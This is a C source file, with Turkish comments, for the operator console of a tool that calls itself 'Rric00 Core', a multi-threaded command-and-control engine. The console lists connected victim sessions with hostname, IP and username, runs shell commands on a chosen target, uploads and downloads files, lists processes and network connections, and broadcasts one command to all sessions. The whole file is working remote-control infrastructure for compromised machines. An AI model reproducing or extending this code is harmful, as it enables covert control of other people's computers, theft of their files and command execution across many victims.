/*
 * Operatör Konsol Arayüzü (Lobby + Session Komutları)
 * console.c
 *
 * V2-1.3 — Operatör konsol döngüsü ve lobby komutları.
 */

#include "console.h"
#include "server.h"
#include "../../include/session.h"
#include "../../include/config.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <pthread.h>

/* ── ANSI Renk Tanımları ── */
#define CLR_RESET   "\033[0m"
#define CLR_RED     "\033[1;31m"
#define CLR_GREEN   "\033[1;32m"
#define CLR_YELLOW  "\033[1;33m"
#define CLR_BLUE    "\033[1;34m"
#define CLR_MAGENTA "\033[1;35m"
#define CLR_CYAN    "\033[1;36m"
#define CLR_WHITE   "\033[1;37m"
#define CLR_GRAY    "\033[0;90m"

static void console_print_banner(void)
{
    printf(CLR_RED
        "  ____       _      ___   ___  \n"
        " |  _ \\ _ __(_) ___/ _ \\ / _ \\ \n"
        " | |_) | '__| |/ __| | | | | | |\n"
        " |  _ <| |  | | (__| |_| | |_| |\n"
        " |_| \\_\\_|  |_|\\___|\\___/ \\___/ \n"
        CLR_RESET);
    printf(CLR_GRAY " ──────────────────────────────────────────────────\n" CLR_RESET);
    printf(" " CLR_WHITE "Rric00 Core v%s" CLR_RESET " | Multi-Threaded C2 Engine\n", VERSION_STRING);
    printf(CLR_GRAY " Type " CLR_YELLOW "'help'" CLR_GRAY " to view available commands.\n" CLR_RESET);
    printf(CLR_GRAY " ──────────────────────────────────────────────────\n\n" CLR_RESET);
}

static void console_cmd_help(void)
{
    printf("\n" CLR_WHITE "Available Lobby Commands:" CLR_RESET "\n");
    printf("  " CLR_YELLOW "%-18s" CLR_RESET " %s\n", "sessions", "List all active client sessions in formatted table");
    printf("  " CLR_YELLOW "%-18s" CLR_RESET " %s\n", "use <id>", "Interact with a specific session by ID");
    printf("  " CLR_YELLOW "%-18s" CLR_RESET " %s\n", "kill <id>", "Terminate an active session and close socket");
    printf("  " CLR_YELLOW "%-18s" CLR_RESET " %s\n", "broadcast <cmd>", "Execute command across all active sessions");
    printf("  " CLR_YELLOW "%-18s" CLR_RESET " %s\n", "help", "Show this help menu");
    printf("  " CLR_YELLOW "%-18s" CLR_RESET " %s\n\n", "exit", "Shutdown server and disconnect all clients");
}

/*
 * V2-1.3.2: sessions komutu implementasyonu.
 * Sistemdeki tüm aktif ve kayıtlı oturumları tablo formatında listeler.
 */
static void console_cmd_sessions(void)
{
    session_t *list[MAX_CLIENTS];
    int count = 0;

    if (session_get_all(list, &count) != 0 || count == 0) {
        printf("\n" CLR_YELLOW "[*]" CLR_RESET " No active sessions registered.\n\n");
        return;
    }

    printf("\n");
    printf(CLR_CYAN " %-4s %-14s %-16s %-10s %-12s %-9s %-10s\n" CLR_RESET,
           "ID", "Hostname", "IP", "OS", "User", "Status", "Connected");
    printf(CLR_GRAY " %-4s %-14s %-16s %-10s %-12s %-9s %-10s\n" CLR_RESET,
           "--", "--------", "--", "--", "----", "------", "---------");

    time_t now = time(NULL);

    for (int i = 0; i < count; i++) {
        session_t *s = list[i];
        if (!s) continue;

        /* Bağlantı süresi biçimlendirme */
        int elapsed = (int)difftime(now, s->connected_at);
        char conn_str[32];
        if (elapsed < 0) {
            snprintf(conn_str, sizeof(conn_str), "just now");
        } else if (elapsed < 60) {
            snprintf(conn_str, sizeof(conn_str), "%ds ago", elapsed);
        } else if (elapsed < 3600) {
            snprintf(conn_str, sizeof(conn_str), "%dm ago", elapsed / 60);
        } else if (elapsed < 86400) {
            snprintf(conn_str, sizeof(conn_str), "%dh ago", elapsed / 3600);
        } else {
            snprintf(conn_str, sizeof(conn_str), "%dd ago", elapsed / 86400);
        }

        /* Status renklendirme */
        const char *status_str;
        const char *status_clr;
        switch (s->status) {
            case SESSION_ACTIVE:
                status_str = "Active";
                status_clr = CLR_GREEN;
                break;
            case SESSION_IDLE:
                status_str = "Idle";
                status_clr = CLR_YELLOW;
                break;
            case SESSION_DEAD:
            default:
                status_str = "Dead";
                status_clr = CLR_RED;
                break;
        }

        const char *host = (s->hostname[0] != '\0') ? s->hostname : "Unknown";
        const char *os   = (s->os_info[0] != '\0') ? s->os_info : "Unknown";
        const char *user = (s->username[0] != '\0') ? s->username : "Unknown";

        printf(" %-4d %-14.14s %-16.16s %-10.10s %-12.12s %s%-9s" CLR_RESET " %-10s\n",
               s->id,
               host,
               s->remote_ip,
               os,
               user,
               status_clr,
               status_str,
               conn_str);
    }
    printf("\n");
}

/*
 * console_send_command:
 *   Komutu hedef oturumun komut kuyruğuna (cmd_queue) yazar ve session worker
 *   thread'inin cevabı response_buffer'a yazıp resp_done sinyali vermesini bekler.
 *   out_buf != NULL ise cevabı oraya kopyalar, aksi halde doğrudan stdout'a basar.
 *   Dönüş değeri: 0 = Başarılı, -1 = Hata / Zaman aşımı / Oturum kapandı.
 */
static int console_send_command(session_t *sess, const char *cmd, char *out_buf, size_t out_size)
{
    if (!sess || !cmd) return -1;

    /* 1. Komutu cmd_buffer'a atomik olarak yaz */
    pthread_mutex_lock(&sess->cmd_lock);
    if (sess->status == SESSION_DEAD) {
        pthread_mutex_unlock(&sess->cmd_lock);
        return -1;
    }
    strncpy(sess->cmd_buffer, cmd, sizeof(sess->cmd_buffer) - 1);
    sess->cmd_buffer[sizeof(sess->cmd_buffer) - 1] = '\0';
    sess->cmd_pending = 1;
    pthread_cond_signal(&sess->cmd_ready);
    pthread_mutex_unlock(&sess->cmd_lock);

    /* 2. Session worker'dan gelecek cevabı bekle (RECV_TIMEOUT_SEC ile sınırlı) */
    pthread_mutex_lock(&sess->resp_lock);
    while (!sess->response_ready && sess->status != SESSION_DEAD) {
        struct timespec ts;
        clock_gettime(CLOCK_REALTIME, &ts);
        ts.tv_sec += RECV_TIMEOUT_SEC;

        int rc = pthread_cond_timedwait(&sess->resp_done, &sess->resp_lock, &ts);
        if (rc != 0) {
            /* Zaman aşımı */
            pthread_mutex_unlock(&sess->resp_lock);
            if (out_buf) {
                snprintf(out_buf, out_size, "[ERROR] Command timed out waiting for session response.");
            } else {
                printf(CLR_RED "[!]" CLR_RESET " Timeout waiting for session #%d response.\n", sess->id);
            }
            return -1;
        }
    }

    if (sess->status == SESSION_DEAD && !sess->response_ready) {
        pthread_mutex_unlock(&sess->resp_lock);
        if (out_buf) {
            snprintf(out_buf, out_size, "[ERROR] Session disconnected.");
        } else {
            printf(CLR_RED "[!]" CLR_RESET " Session #%d disconnected.\n", sess->id);
        }
        return -1;
    }

    if (out_buf) {
        strncpy(out_buf, sess->response_buffer, out_size - 1);
        out_buf[out_size - 1] = '\0';
    } else {
        printf("%s\n", sess->response_buffer);
    }

    sess->response_ready = 0;
    pthread_mutex_unlock(&sess->resp_lock);
    return 0;
}

/*
 * console_session_interact:
 *   Seçili oturum modunda prompt gösterir (Rric00 [Hostname] >) ve
 *   komutları session thread'ine iletir. 'background' veya 'bg' ile lobby'e döner.
 */
static void console_session_interact(session_t *sess)
{
    char line[4096];
    const char *target_name = (sess->hostname[0] != '\0') ? sess->hostname : sess->remote_ip;

    while (1) {
        if (server_is_shutdown_requested()) {
            printf(CLR_YELLOW "\n[*] Shutdown signal received. Exiting session...\n" CLR_RESET);
            session_update_status(sess->id, SESSION_IDLE);
            break;
        }

        if (session_get_status(sess) == SESSION_DEAD) {
            printf(CLR_RED "[!]" CLR_RESET " Session #%d has ended. Returning to lobby.\n", sess->id);
            break;
        }

        printf(CLR_RED "Rric00" CLR_RESET " [" CLR_CYAN "%s" CLR_RESET "] > ", target_name);
        fflush(stdout);

        if (fgets(line, sizeof(line), stdin) == NULL) {
            printf("\n");
            session_update_status(sess->id, SESSION_IDLE);
            break;
        }

        line[strcspn(line, "\r\n")] = '\0';

        char *cmd_ptr = line;
        while (*cmd_ptr == ' ' || *cmd_ptr == '\t') cmd_ptr++;
        if (*cmd_ptr == '\0') continue;

        if (strcmp(cmd_ptr, "background") == 0 || strcmp(cmd_ptr, "bg") == 0) {
            session_update_status(sess->id, SESSION_IDLE);
            printf(CLR_GREEN "[*]" CLR_RESET " Backgrounding session #%d. Returning to lobby.\n", sess->id);
            break;
        }

        if (strcmp(cmd_ptr, "help") == 0) {
            printf("\n" CLR_WHITE "Session Commands:" CLR_RESET "\n");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "sysinfo", "Display target system information");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "shell <cmd>", "Execute system shell command on target");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "upload <local_path>", "Upload a local file to target client");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "download <remote_path>", "Download a file from target to server");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "proclist", "List running processes on target");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "netstat", "Show active network connections on target");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n", "bg / background", "Background session and return to lobby");
            printf("  " CLR_YELLOW "%-24s" CLR_RESET " %s\n\n", "exit", "Terminate connection with this client");
            continue;
        }

        if (strcmp(cmd_ptr, "upload") == 0) {
            printf(CLR_YELLOW "[!] Usage: upload <local_filepath>\n" CLR_RESET);
            continue;
        }
        if (strcmp(cmd_ptr, "download") == 0) {
            printf(CLR_YELLOW "[!] Usage: download <remote_filepath>\n" CLR_RESET);
            continue;
        }

        /* Komutu ilet */
        console_send_command(sess, cmd_ptr, NULL, 0);
    }
}

/*
 * V2-1.3.3: use <id> komutu implementasyonu.
 * Belirtilen ID'ye sahip oturuma geçiş yapar.
 */
static void console_cmd_use(int id)
{
    /* Use-after-free koruması için referansı artırarak oturumu al */
    session_t *sess = session_acquire(id);
    if (!sess) {
        printf(CLR_RED "[!]" CLR_RESET " Session #%d not found.\n", id);
        return;
    }

    if (session_get_status(sess) == SESSION_DEAD) {
        printf(CLR_RED "[!]" CLR_RESET " Session #%d is DEAD. Cannot interact.\n", id);
        session_release(sess);
        return;
    }

    session_update_status(id, SESSION_ACTIVE);
    const char *target_name = (sess->hostname[0] != '\0') ? sess->hostname : sess->remote_ip;
    printf(CLR_GREEN "[*]" CLR_RESET " Interacting with session #%d (%s).\n", id, target_name);
    printf(CLR_GRAY "    Type 'background' or 'bg' to return to lobby.\n\n" CLR_RESET);

    console_session_interact(sess);

    /* Konsol oturum etkileşiminden ayrıldığında referansı güvenle bırak */
    session_release(sess);
}

/*
 * V2-1.3.4: kill <id> komutu implementasyonu.
 * Operatörden onay alarak belirtilen oturumu ve soketi sonlandırır.
 */
static void console_cmd_kill(int id)
{
    /* Use-after-free koruması için referans edin */
    session_t *sess = session_acquire(id);
    if (!sess) {
        printf(CLR_RED "[!]" CLR_RESET " Session #%d not found.\n", id);
        return;
    }

    if (session_get_status(sess) == SESSION_DEAD) {
        printf(CLR_YELLOW "[*]" CLR_RESET " Session #%d is already DEAD.\n", id);
        session_release(sess);
        return;
    }

    const char *target_name = (sess->hostname[0] != '\0') ? sess->hostname : sess->remote_ip;
    printf(CLR_YELLOW "[?]" CLR_RESET " Session #%d (%s) sonlandırılsın mı? (y/n): ", id, target_name);
    fflush(stdout);

    char confirm[16];
    if (fgets(confirm, sizeof(confirm), stdin) == NULL) {
        printf("\n");
        session_release(sess);
        return;
    }

    confirm[strcspn(confirm, "\r\n")] = '\0';
    if (confirm[0] == 'y' || confirm[0] == 'Y') {
        session_update_status(id, SESSION_DEAD);
        CLOSE_SOCKET(sess->socket_fd);

        /* Bekleyen worker thread'i uyandırmak için kill sentinel sinyali gönder */
        pthread_mutex_lock(&sess->cmd_lock);
        sess->cmd_pending = 1;
        strncpy(sess->cmd_buffer, "__KILL__", sizeof(sess->cmd_buffer) - 1);
        sess->cmd_buffer[sizeof(sess->cmd_buffer) - 1] = '\0';
        pthread_cond_signal(&sess->cmd_ready);
        pthread_mutex_unlock(&sess->cmd_lock);

        /* Bekleyen cevap koşulu varsa sinyalle */
        pthread_mutex_lock(&sess->resp_lock);
        pthread_cond_broadcast(&sess->resp_done);
        pthread_mutex_unlock(&sess->resp_lock);

        printf(CLR_GREEN "[*]" CLR_RESET " Session #%d terminated.\n", id);
    } else {
        printf(CLR_YELLOW "[*]" CLR_RESET " Termination cancelled.\n");
    }

    /* Konsol işlemi bitince referansı serbest bırak */
    session_release(sess);
}

/*
 * V2-1.3.5: broadcast <cmd> komutu implementasyonu.
 * Tüm ACTIVE ve IDLE oturumlara belirtilen komutu gönderir ve
 * her birinden gelen cevabı sırayla ekrana basar.
 */
static void console_cmd_broadcast(const char *cmd)
{
    if (!cmd || strlen(cmd) == 0) {
        printf(CLR_YELLOW "[!]" CLR_RESET " Usage: broadcast <command>\n");
        return;
    }

    session_t *list[MAX_CLIENTS];
    int count = 0;

    if (session_get_all(list, &count) != 0 || count == 0) {
        printf("\n" CLR_YELLOW "[*]" CLR_RESET " No active sessions to broadcast.\n\n");
        return;
    }

    printf("\n" CLR_CYAN "[*]" CLR_RESET " Broadcasting '%s' to %d session(s)...\n\n", cmd, count);

    for (int i = 0; i < count; i++) {
        session_t *s = list[i];
        if (!s) continue;

        /* Broadcast süresince oturumun bellekten silinmesini önle */
        session_retain(s);
        if (session_get_status(s) == SESSION_DEAD) {
            session_release(s);
            continue;
        }

        const char *target_name = (s->hostname[0] != '\0') ? s->hostname : s->remote_ip;
        char resp_buf[65536];
        memset(resp_buf, 0, sizeof(resp_buf));

        int rc = console_send_command(s, cmd, resp_buf, sizeof(resp_buf));
        /* Çıktının sonundaki newline'ı temizle */
        resp_buf[strcspn(resp_buf, "\r\n")] = '\0';

        if (rc == 0) {
            printf("[" CLR_CYAN "Session #%d - %s" CLR_RESET "] %s\n",
                   s->id, target_name, resp_buf);
        } else {
            printf("[" CLR_RED "Session #%d - %s" CLR_RESET "] %s\n",
                   s->id, target_name, resp_buf[0] != '\0' ? resp_buf : "Failed to receive response");
        }

        session_release(s);
    }
    printf("\n");
}

/*
 * console_run:
 *   Lobby komut döngüsü (V2-1.3.1).
 *   Prompt: Rric00 > 
 */
void console_run(void)
{
    console_print_banner();
    char line[4096];

    while (1) {
        if (server_is_shutdown_requested()) {
            printf(CLR_YELLOW "\n[*] Shutdown signal detected. Exiting lobby...\n" CLR_RESET);
            break;
        }

        printf(CLR_RED "Rric00" CLR_RESET " > ");
        fflush(stdout);

        if (fgets(line, sizeof(line), stdin) == NULL) {
            printf("\n");
            if (server_is_shutdown_requested()) {
                printf(CLR_YELLOW "[*]" CLR_RESET " Shutdown signal caught. Exiting lobby...\n");
            }
            break;
        }

        /* Sondaki newline ve carriage return karakterlerini sil */
        line[strcspn(line, "\r\n")] = '\0';

        /* Baş ve sondaki boşlukları geç */
        char *cmd_ptr = line;
        while (*cmd_ptr == ' ' || *cmd_ptr == '\t') {
            cmd_ptr++;
        }

        if (*cmd_ptr == '\0') {
            continue;
        }

        if (strcmp(cmd_ptr, "help") == 0 || strcmp(cmd_ptr, "?") == 0) {
            console_cmd_help();
        } else if (strcmp(cmd_ptr, "exit") == 0 || strcmp(cmd_ptr, "quit") == 0) {
            printf(CLR_YELLOW "[*]" CLR_RESET " Operator requested shutdown. Exiting lobby...\n");
            server_request_shutdown();
            break;
        } else if (strcmp(cmd_ptr, "sessions") == 0) {
            console_cmd_sessions();
        } else if (strncmp(cmd_ptr, "use ", 4) == 0) {
            int id = atoi(cmd_ptr + 4);
            console_cmd_use(id);
        } else if (strncmp(cmd_ptr, "kill ", 5) == 0) {
            int id = atoi(cmd_ptr + 5);
            console_cmd_kill(id);
        } else if (strncmp(cmd_ptr, "broadcast ", 10) == 0) {
            const char *b_cmd = cmd_ptr + 10;
            while (*b_cmd == ' ') b_cmd++;
            console_cmd_broadcast(b_cmd);
        } else {
            printf(CLR_RED "[!]" CLR_RESET " Unknown command: '%s'. Type 'help' for available commands.\n", cmd_ptr);
        }
    }
}
